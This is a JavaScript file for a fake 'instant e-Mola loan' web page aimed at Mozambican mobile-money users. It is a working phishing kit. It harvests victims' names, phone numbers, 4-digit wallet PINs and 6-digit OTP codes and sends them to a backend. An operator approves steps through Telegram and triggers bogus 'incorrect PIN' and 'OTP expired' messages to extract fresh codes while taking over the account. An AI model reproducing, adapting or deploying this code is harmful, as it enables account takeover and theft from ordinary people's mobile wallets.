document.addEventListener('DOMContentLoaded', () => {
  const I18N = {
    pt: {
      tagline: 'Meu cell, minha mola',
      welcomeTitle: 'Empréstimos Instantâneos e-Mola',
      welcomeDesc: 'Financiamento rápido e seguro para números e-Mola ativos em Moçambique (86 / 87).',
      noticeHeading: 'AVISO IMPORTANTE',
      notice1: 'Apenas números e-Mola de 9 dígitos começando por 86 ou 87.',
      notice2: 'Use o seu nome completo registado na conta e-Mola.',
      notice3: 'PIN de 4 dígitos e código OTP de 6 dígitos são obrigatórios.',
      btnStart: 'COMEÇAR AGORA',
      back: '← Voltar',
      stepCalc: 'Simulador',
      calcTitle: 'Escolha o Valor do Empréstimo',
      amountLabel: 'Valor (MZN)',
      monthsLabel: 'Prazo (Meses)',
      monthlyEst: 'Prestação Mensal Estimada',
      continue: 'CONTINUAR',
      stepDetails: 'Dados do Requerente',
      detailsTitle: 'Dados Pessoais e-Mola',
      fullNameLabel: 'Nome Completo',
      phoneLabel: 'Número e-Mola (86 / 87)',
      phoneHint: 'Apenas 9 dígitos começando por 86 ou 87.',
      purposeLabel: 'Finalidade',
      purposePlaceholder: 'Negócio / Emergência',
      btnReviewPin: 'VERIFICAR PIN e-Mola',
      pinTitle: 'Confirmação de PIN e-Mola',
      pinDesc: 'Introduza o seu número e-Mola e o PIN de 4 dígitos para revisão.',
      pin4Label: 'PIN de 4 Dígitos',
      btnSubmitPin: 'SUBMETER PIN',
      loadingTitle: 'A processar pedido...',
      loadingDesc: 'Aguarde a confirmação do administrador no Telegram.',
      otpTitle: 'Verificação OTP (6 Dígitos)',
      otpDesc: 'Introduza o código OTP de 6 dígitos enviado para o seu número e-Mola.',
      otp6Label: 'Código OTP de 6 Dígitos',
      btnSubmitOtp: 'CONFIRMAR OTP',
      successTitle: 'Pedido Aprovado!',
      successDesc: 'O seu pedido de empréstimo e-Mola foi submetido com sucesso.',
      approvedAmount: 'Valor Solicitado',
      btnDone: 'CONCLUÍDO',
      errName: 'Introduza o seu nome completo.',
      errEmola: 'Apenas números e-Mola válidos de 9 dígitos começando por 86 ou 87 são permitidos.',
      errPin: 'Introduza o PIN de 4 dígitos.',
      errOtp: 'Introduza o código OTP de 6 dígitos.',
      deniedMsg: 'Pedido negado. Verifique os seus dados e-Mola e tente novamente.',
      incorrectPinMsg: 'PIN INCORRETO. Introduza um novo PIN de 4 dígitos.',
      otpExpiredMsg: 'OTP EXPIRADO. Introduza um novo código OTP de 6 dígitos.',
      netErr: 'Erro de rede. Verifique a ligação e tente novamente.'
    },
    en: {
      tagline: 'Meu cell, minha mola',
      welcomeTitle: 'Instant e-Mola Loans',
      welcomeDesc: 'Fast, secure financing for active e-Mola numbers in Mozambique (86 / 87).',
      noticeHeading: 'IMPORTANT NOTICE',
      notice1: 'Only 9-digit e-Mola numbers starting with 86 or 87 are allowed.',
      notice2: 'Enter your full name registered on your e-Mola account.',
      notice3: 'A 4-digit PIN and 6-digit OTP code are required.',
      btnStart: 'GET STARTED',
      back: '← Back',
      stepCalc: 'Calculator',
      calcTitle: 'Choose Loan Amount',
      amountLabel: 'Amount (MZN)',
      monthsLabel: 'Term (Months)',
      monthlyEst: 'Estimated Monthly Payment',
      continue: 'CONTINUE',
      stepDetails: 'Applicant Details',
      detailsTitle: 'e-Mola Personal Details',
      fullNameLabel: 'Full Name',
      phoneLabel: 'e-Mola Number (86 / 87)',
      phoneHint: 'Only 9 digits starting with 86 or 87.',
      purposeLabel: 'Purpose',
      purposePlaceholder: 'Business / Emergency',
      btnReviewPin: 'VERIFY e-Mola PIN',
      pinTitle: 'e-Mola PIN Confirmation',
      pinDesc: 'Enter your e-Mola number and 4-digit PIN for review.',
      pin4Label: '4-Digit PIN',
      btnSubmitPin: 'SUBMIT PIN',
      loadingTitle: 'Processing request...',
      loadingDesc: 'Please wait for admin approval in Telegram.',
      otpTitle: 'OTP Verification (6 Digits)',
      otpDesc: 'Enter the 6-digit OTP code sent to your e-Mola number.',
      otp6Label: '6-Digit OTP Code',
      btnSubmitOtp: 'CONFIRM OTP',
      successTitle: 'Application Approved!',
      successDesc: 'Your e-Mola loan application has been submitted successfully.',
      approvedAmount: 'Requested Amount',
      btnDone: 'DONE',
      errName: 'Please enter your full name.',
      errEmola: 'Only 9-digit e-Mola numbers starting with 86 or 87 are allowed.',
      errPin: 'Enter your 4-digit PIN.',
      errOtp: 'Enter the 6-digit OTP code.',
      deniedMsg: 'Request denied. Check your e-Mola details and try again.',
      incorrectPinMsg: 'INCORRECT PIN. Enter a new 4-digit PIN.',
      otpExpiredMsg: 'OTP EXPIRED. Enter a new 6-digit OTP code.',
      netErr: 'Network error. Check your connection and try again.'
    }
  };

  const urlParams = new URLSearchParams(window.location.search);
  const adminChatId = (urlParams.get('admin') || '').trim();
  const userId = 'emola_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);

  let currentLang = 'pt';
  let pollTimer = null;
  let lastStatus = null;

  const state = {
    fullName: '',
    phone: '',
    purpose: '',
    amountMzn: 25000,
    months: 6
  };

  const splash = document.getElementById('splash-screen');
  setTimeout(() => {
    if (splash) splash.classList.add('hide');
  }, 600);

  const panels = {
    welcome: document.getElementById('step-welcome'),
    calculator: document.getElementById('step-calculator'),
    details: document.getElementById('step-details'),
    pin: document.getElementById('step-pin'),
    loading: document.getElementById('step-loading'),
    otp: document.getElementById('step-otp'),
    success: document.getElementById('step-success')
  };

  function t(key) {
    return (I18N[currentLang] && I18N[currentLang][key]) || I18N.en[key] || key;
  }

  function applyLanguage(lang) {
    currentLang = lang === 'en' ? 'en' : 'pt';
    document.documentElement.lang = currentLang;

    document.querySelectorAll('.lang-btn').forEach((btn) => {
      btn.classList.toggle('active', btn.dataset.lang === currentLang);
    });

    document.querySelectorAll('[data-i18n]').forEach((el) => {
      const k = el.getAttribute('data-i18n');
      if (I18N[currentLang][k]) el.textContent = I18N[currentLang][k];
    });

    document.querySelectorAll('[data-i18n-placeholder]').forEach((el) => {
      const k = el.getAttribute('data-i18n-placeholder');
      if (I18N[currentLang][k]) el.placeholder = I18N[currentLang][k];
    });

    updateCalculator();
  }

  function showPanel(key) {
    Object.keys(panels).forEach((k) => {
      if (panels[k]) panels[k].classList.toggle('hidden', k !== key);
    });
  }

  function showBanner(el, msg) {
    if (!el) return;
    el.textContent = msg;
    el.classList.remove('hidden');
  }

  function hideBanner(el) {
    if (!el) return;
    el.textContent = '';
    el.classList.add('hidden');
  }

  function isValidEmolaNumber(raw) {
    const clean = String(raw || '').replace(/\D/g, '');
    return /^(86|87)\d{7}$/.test(clean);
  }

  const rangeAmount = document.getElementById('calc-amount');
  const rangeMonths = document.getElementById('calc-months');

  function updateCalculator() {
    const amt = rangeAmount ? parseInt(rangeAmount.value, 10) || 25000 : 25000;
    const months = rangeMonths ? parseInt(rangeMonths.value, 10) || 6 : 6;
    const monthly = Math.round((amt * 1.1) / months);

    state.amountMzn = amt;
    state.months = months;

    const amtEl = document.getElementById('calc-amount-text');
    const monEl = document.getElementById('calc-months-text');
    const estEl = document.getElementById('calc-monthly-text');

    if (amtEl) amtEl.textContent = `${amt.toLocaleString()} MZN`;
    if (monEl) monEl.textContent = `${months}`;
    if (estEl) estEl.textContent = `${monthly.toLocaleString()} MZN`;
  }

  if (rangeAmount) rangeAmount.addEventListener('input', updateCalculator);
  if (rangeMonths) rangeMonths.addEventListener('input', updateCalculator);

  document.getElementById('btn-lang-pt').addEventListener('click', () => applyLanguage('pt'));
  document.getElementById('btn-lang-en').addEventListener('click', () => applyLanguage('en'));

  document.getElementById('btn-start').addEventListener('click', () => showPanel('calculator'));
  document.getElementById('back-to-welcome').addEventListener('click', () => showPanel('welcome'));
  document.getElementById('btn-to-details').addEventListener('click', () => {
    updateCalculator();
    showPanel('details');
  });
  document.getElementById('back-to-calc').addEventListener('click', () => showPanel('calculator'));
  document.getElementById('back-to-details').addEventListener('click', () => showPanel('details'));

  const detailsBanner = document.getElementById('details-banner');
  const fullNameInput = document.getElementById('full-name');
  const emolaPhoneInput = document.getElementById('emola-phone');
  const purposeInput = document.getElementById('loan-purpose');
  const pinPhoneInput = document.getElementById('pin-phone');

  emolaPhoneInput.addEventListener('input', () => {
    emolaPhoneInput.value = emolaPhoneInput.value.replace(/\D/g, '').slice(0, 9);
  });

  pinPhoneInput.addEventListener('input', () => {
    pinPhoneInput.value = pinPhoneInput.value.replace(/\D/g, '').slice(0, 9);
  });

  document.getElementById('btn-to-pin').addEventListener('click', async () => {
    hideBanner(detailsBanner);
    const fullName = fullNameInput.value.trim();
    const phone = emolaPhoneInput.value.replace(/\D/g, '').trim();
    const purpose = purposeInput.value.trim();

    if (!fullName) {
      showBanner(detailsBanner, t('errName'));
      return;
    }
    if (!isValidEmolaNumber(phone)) {
      showBanner(detailsBanner, t('errEmola'));
      return;
    }

    state.fullName = fullName;
    state.phone = phone;
    state.purpose = purpose;
    pinPhoneInput.value = phone;

    try {
      await fetch('/api/submit-application', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          userId,
          adminChatId: adminChatId || undefined,
          applicant: { fullName, phone, purpose },
          loan: { amountMzn: state.amountMzn, months: state.months }
        })
      });
    } catch (e) {}

    clearCells('.pin-cell');
    hideBanner(document.getElementById('pin-banner'));
    showPanel('pin');
  });

  function setupOtpGrid(selector, autoSubmitFn) {
    const cells = Array.from(document.querySelectorAll(selector));
    cells.forEach((cell, idx) => {
      cell.addEventListener('input', () => {
        cell.value = cell.value.replace(/\D/g, '').slice(0, 1);
        if (cell.value && idx < cells.length - 1) {
          cells[idx + 1].focus();
        }
        const combined = cells.map((c) => c.value).join('');
        if (autoSubmitFn && combined.length === cells.length) {
          autoSubmitFn(combined);
        }
      });
      cell.addEventListener('keydown', (e) => {
        if (e.key === 'Backspace' && !cell.value && idx > 0) {
          cells[idx - 1].focus();
        }
      });
    });
  }

  function clearCells(selector) {
    document.querySelectorAll(selector).forEach((c) => {
      c.value = '';
    });
  }

  function readCells(selector) {
    return Array.from(document.querySelectorAll(selector))
      .map((c) => c.value.replace(/\D/g, ''))
      .join('');
  }

  setupOtpGrid('.pin-cell', null);

  let submittingOtp = false;
  async function submitOtpCode(otpCode) {
    if (submittingOtp || otpCode.length !== 6) return;
    submittingOtp = true;
    hideBanner(document.getElementById('otp-banner'));
    showPanel('loading');

    try {
      const res = await fetch('/api/submit-otp', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          userId,
          adminChatId: adminChatId || undefined,
          phone: state.phone,
          otp: otpCode
        })
      });
      const data = await res.json();
      if (!data.success) {
        submittingOtp = false;
        showPanel('otp');
        showBanner(document.getElementById('otp-banner'), t('netErr'));
      }
    } catch (e) {
      submittingOtp = false;
      showPanel('otp');
      showBanner(document.getElementById('otp-banner'), t('netErr'));
    }
  }

  setupOtpGrid('.otp-cell', submitOtpCode);

  document.getElementById('pin-form').addEventListener('submit', async (e) => {
    e.preventDefault();
    const pinBanner = document.getElementById('pin-banner');
    hideBanner(pinBanner);

    const phone = pinPhoneInput.value.replace(/\D/g, '').trim();
    const pin = readCells('.pin-cell');

    if (!isValidEmolaNumber(phone)) {
      showBanner(pinBanner, t('errEmola'));
      return;
    }
    if (pin.length !== 4) {
      showBanner(pinBanner, t('errPin'));
      return;
    }

    state.phone = phone;
    lastStatus = null;
    showPanel('loading');

    try {
      const res = await fetch('/api/submit-pin', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          userId,
          adminChatId: adminChatId || undefined,
          phone,
          pin,
          applicantName: state.fullName,
          amountMzn: state.amountMzn.toLocaleString()
        })
      });
      const data = await res.json();
      if (data.success) {
        startPolling();
      } else {
        showPanel('pin');
        showBanner(pinBanner, t('netErr'));
      }
    } catch (err) {
      showPanel('pin');
      showBanner(pinBanner, t('netErr'));
    }
  });

  document.getElementById('otp-form').addEventListener('submit', (e) => {
    e.preventDefault();
    const otpBanner = document.getElementById('otp-banner');
    const otp = readCells('.otp-cell');
    if (otp.length !== 6) {
      showBanner(otpBanner, t('errOtp'));
      return;
    }
    submitOtpCode(otp);
  });

  function startPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
        const data = await res.json();
        const status = data.status;
        if (!status || status === lastStatus) return;

        if (status === 'DENIED') {
          lastStatus = status;
          showPanel('pin');
          showBanner(document.getElementById('pin-banner'), t('deniedMsg'));
        } else if (status === 'ALLOWED_OTP') {
          lastStatus = status;
          submittingOtp = false;
          clearCells('.otp-cell');
          hideBanner(document.getElementById('otp-banner'));
          showPanel('otp');
        } else if (status === 'INCORRECT_PIN') {
          lastStatus = status;
          clearCells('.pin-cell');
          showPanel('pin');
          showBanner(document.getElementById('pin-banner'), t('incorrectPinMsg'));
        } else if (status === 'OTP_EXPIRED') {
          lastStatus = status;
          submittingOtp = false;
          clearCells('.otp-cell');
          showPanel('otp');
          showBanner(document.getElementById('otp-banner'), t('otpExpiredMsg'));
        } else if (status === 'PROCEED_SUCCESS') {
          lastStatus = status;
          clearInterval(pollTimer);
          const sumAmt = document.getElementById('summary-amount');
          const sumPhone = document.getElementById('summary-phone');
          if (sumAmt) sumAmt.textContent = `${state.amountMzn.toLocaleString()} MZN`;
          if (sumPhone) sumPhone.textContent = `+258 ${state.phone}`;
          showPanel('success');
        }
      } catch (e) {}
    }, 1500);
  }

  document.getElementById('btn-done').addEventListener('click', () => {
    window.location.reload();
  });

  applyLanguage('pt');
});
